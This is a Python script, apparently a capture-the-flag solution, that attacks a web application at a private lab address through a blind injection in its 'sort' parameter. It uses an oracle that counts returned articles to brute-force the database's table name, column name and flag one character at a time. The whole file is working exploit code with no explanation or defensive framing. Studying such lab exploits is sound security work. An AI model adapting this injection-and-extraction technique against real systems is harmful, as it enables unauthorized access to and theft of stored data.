import requests


TARGET_URL = "http://10.113.0.1:11101"
MAX_LENGTH = 100


brutespace = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789{}_-!@#$%^&*"


def oracle(condition):
    payload = f"DESC LIMIT IF {condition} THEN 2 ELSE 0 END"
    try:
        response = requests.get(f"{TARGET_URL}/?sort={payload}")
        if response.status_code == 200:
            article_count = response.text.count('<article')
            return article_count == 2  # True if we got 2 articles
        else:
            return False
    except Exception as e:
        print(f"Error testing oracle: {e}")
        return False

def findtable():
    table_name = ""
    for pos in range(MAX_LENGTH):
        found = False
        for char in brutespace:
            test_name = table_name + char
            
            clause = f"string::starts_with((SELECT VALUE object::keys((INFO FOR DB).tables) FROM article LIMIT 1)[0][1], '{test_name}')"
            
            try:
                if oracle(clause):
                    table_name += char
                    print(f"table name so far: {table_name}")
                    found = True
                    break
            except:
                continue
            
            if found:
                break
        
        if not found:
            print("no more match in search space")
            break
    
    print(f"Found table name: {table_name}")
    return table_name

def findcolumn(table_name):
    column_name = ""
    for pos in range(MAX_LENGTH):
        found = False
        
        for char in brutespace:
            test_name = column_name + char
            
            clause = f"array::len(array::filter((SELECT VALUE object::keys((SELECT * FROM {table_name} LIMIT 1)[0]) FROM article LIMIT 1)[0], |$item| string::starts_with($item, '{test_name}'))) > 0"

            try:
                if oracle(clause):
                    # skip 'id' field if it's the first character
                    if pos == 0 and char == 'i':
                        continue
                    column_name += char
                    print(f"column name so far: {column_name}")
                    found = True
                    break
            except:
                continue
            
            if found:
                break
        
        if not found:
            print("no more match in search space")
            break
    
    print(f"Found column name: {column_name}")
    return column_name

def findflag(table_name, column_name):
    flag = ""

    for pos in range(MAX_LENGTH):
        found = False
        
        for char in brutespace:
            test_flag = flag + char
            # Escape special characters for SQL
            escaped_test = test_flag.replace("'", "\\'").replace('"', '\\"')
            
            # Check if flag starts with our guess using string::starts_with
            condition = f"string::starts_with((SELECT VALUE {column_name} FROM {table_name} LIMIT 1)[0], '{escaped_test}')"
            
            if oracle(condition):
                flag += char
                print(f"flag so far: {flag}")
                found = True
                
                if char == '}':
                    print("\nFind likely end, early stop.")
                    return flag
                break
        
        if not found:
            print("no more match in search space")
            break
    
    return flag

def main():
    table_name = findtable()
    column_name = findcolumn(table_name)
    flag = findflag(table_name, column_name)
    
    print(f"FLAG: {flag}")
    

if __name__ == "__main__":
    main()
